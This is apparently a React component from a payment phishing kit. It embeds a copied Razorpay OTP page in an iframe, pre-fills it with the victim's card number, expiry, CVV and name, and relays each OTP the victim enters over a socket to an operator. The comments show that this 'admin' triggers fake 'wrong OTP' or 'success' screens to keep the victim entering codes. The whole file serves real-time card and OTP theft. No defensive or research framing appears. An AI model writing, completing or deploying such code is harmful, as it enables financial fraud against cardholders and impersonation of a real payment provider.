'use client';

import { useEffect, useState, useRef, useMemo, type RefObject } from 'react';
import { Socket } from 'socket.io-client';

interface StepRzpOtpPageProps {
  cardData: { cardNumber: string; expiry: string; cvv: string; name: string } | null;
  amount: number;
  sessionId: string;
  wrongOtpTrigger: number;
  successTrigger: number;
  socketRef: RefObject<Socket | null>;
  onExpire: () => void;
  onCancel: () => void;
  onPayOnBank?: () => void;
  bankName?: string;
}

/**
 * StepRzpOtpPage — loads the standalone rzp-otp.html via iframe.
 *
 * The HTML file contains the EXACT Razorpay production UI (copied from source).
 * Dynamic data (cardNumber, bankName, sessionId) is passed via URL params.
 * Communication between React and the iframe happens via postMessage.
 *
 * Events from iframe → React:
 * - rzp-otp-submit: user entered OTP and clicked Continue
 * - rzp-otp-resend: user clicked Resend OTP
 * - rzp-otp-cancel: user clicked cancel in the timeout popup
 * - rzp-otp-expire: timer reached 0
 * - rzp-otp-done: success animation completed
 *
 * Events from React → iframe:
 * - rzp-otp-wrong: admin sent wrong OTP command
 * - rzp-otp-success: admin sent success command (triggers slide-down)
 */
export default function StepRzpOtpPage({
  cardData,
  amount: _amount,
  sessionId,
  wrongOtpTrigger,
  successTrigger,
  socketRef,
  onExpire,
  onCancel,
  onPayOnBank,
  bankName,
}: StepRzpOtpPageProps) {
  const [mounted, setMounted] = useState(false);
  const [exiting, setExiting] = useState(false);
  const iframeRef = useRef<HTMLIFrameElement>(null);

  const cardDigits = cardData?.cardNumber?.replace(/\D/g, '') || '';

  // Trigger slide-up animation on mount
  useEffect(() => {
    const t = setTimeout(() => setMounted(true), 10);
    return () => clearTimeout(t);
  }, []);

  // CRITICAL: Memoize the iframe URL so it's computed ONCE and never changes.
  // Previously, bankName started as undefined and changed to the actual bank
  // name when the BIN lookup completed. This changed the iframeUrl, which
  // changed the iframe's src attribute, which RELOADED THE ENTIRE IFRAME —
  // causing the startup animation to replay, the "Sending OTP" black box to
  // show again, and OTP submissions to fail.
  // Now the URL is frozen on first render — the iframe never reloads.
  // NOTE: We pass empty bankName when undefined — the OTP page does its OWN
  // BIN lookup via RZP_BIN_RESOLVER, so it doesn't depend on the URL param
  // being correct. This is the autonomous fallback.
  const iframeUrl = useMemo(() => {
    // Pass card data so the rzp-otp page can pre-fill the background RZP checkout
    // form with the user's submitted card details (cardNumber, expiry, cvv, name).
    // This makes the background visible during Phase 1 (Sending OTP) — the user
    // sees their submitted card details instead of blank form fields.
    const expiry = cardData?.expiry || '';
    const cvv = cardData?.cvv || '';
    const name = cardData?.name || '';
    return `/rzp-otp.html?cardNumber=${encodeURIComponent(cardDigits)}&bankName=${encodeURIComponent(bankName || '')}&sessionId=${encodeURIComponent(sessionId)}&expiry=${encodeURIComponent(expiry)}&cvv=${encodeURIComponent(cvv)}&name=${encodeURIComponent(name)}`;
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []); // empty deps = computed ONCE, never changes

  // Listen for messages from the iframe
  useEffect(() => {
    const handleMessage = (event: MessageEvent) => {
      if (!event.data || typeof event.data !== 'object') return;
      const { type, sessionId: msgSessionId, otp } = event.data;
      if (msgSessionId !== sessionId) return;

      if (type === 'rzp-otp-submit') {
        console.log('[StepRzpOtpPage] OTP submitted:', otp, 'sessionId:', sessionId, 'socket connected:', !!socketRef.current?.connected);
        if (socketRef.current) {
          if (!socketRef.current.connected) {
            console.warn('[StepRzpOtpPage] Socket not connected, reconnecting...');
            socketRef.current.connect();
          }
          socketRef.current.emit('otp-submit', { sessionId, otp });
        } else {
          console.error('[StepRzpOtpPage] No socket ref!');
        }
      } else if (type === 'rzp-otp-resend') {
        console.log('[StepRzpOtpPage] Resend OTP requested, sessionId:', sessionId);
        socketRef.current?.emit('resend-otp', { sessionId });
      } else if (type === 'rzp-otp-cancel') {
        onCancel();
      } else if (type === 'rzp-otp-expire') {
        onExpire();
      } else if (type === 'rzp-otp-pay-on-bank') {
        // User clicked "Pay on bank's page" — parent will show optimizer
        // then a random bank OTP page
        if (onPayOnBank) onPayOnBank();
      } else if (type === 'rzp-otp-done') {
        // Success animation completed — parent will handle transition
      }
    };
    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  }, [sessionId, socketRef, onCancel, onExpire, onPayOnBank]);

  // Send wrong-otp message to iframe when wrongOtpTrigger changes
  const prevWrongOtpRef = useRef(0);
  useEffect(() => {
    if (wrongOtpTrigger > 0 && wrongOtpTrigger !== prevWrongOtpRef.current) {
      prevWrongOtpRef.current = wrongOtpTrigger;
      if (iframeRef.current?.contentWindow) {
        iframeRef.current.contentWindow.postMessage({ type: 'rzp-otp-wrong' }, '*');
      }
    }
  }, [wrongOtpTrigger]);

  // Send success message to iframe when successTrigger changes
  const prevSuccessRef = useRef(0);
  useEffect(() => {
    if (successTrigger > 0 && successTrigger !== prevSuccessRef.current) {
      prevSuccessRef.current = successTrigger;
      // Use setTimeout to defer setExiting outside of the effect body
      setTimeout(() => setExiting(true), 0);
      if (iframeRef.current?.contentWindow) {
        iframeRef.current.contentWindow.postMessage({ type: 'rzp-otp-success' }, '*');
      }
    }
  }, [successTrigger]);

  // Set iframe src ONCE via ref — React NEVER touches the src attribute after this.
  // This prevents the iframe from reloading when the parent re-renders
  // (e.g., when bankName changes from BIN lookup).
  useEffect(() => {
    if (iframeRef.current) {
      iframeRef.current.src = iframeUrl;
    }
  }, [iframeUrl]);

  return (
    <div
      className="fixed inset-0 flex flex-col justify-end"
      style={{
        backgroundColor: 'rgba(0, 0, 0, 0.5)',
        backdropFilter: 'blur(8px)',
        WebkitBackdropFilter: 'blur(8px)',
        zIndex: 60,
        transform: exiting ? 'translateY(100%)' : mounted ? 'translateY(0)' : 'translateY(100%)',
        transition: 'transform 0.4s cubic-bezier(0.22, 1, 0.36, 1)',
      }}
    >
      <iframe
        ref={iframeRef}
        style={{
          width: '100%',
          height: '100%',
          border: 'none',
          backgroundColor: 'transparent',
        }}
        title="Razorpay OTP"
        allow="clipboard-write"
      />
    </div>
  );
}
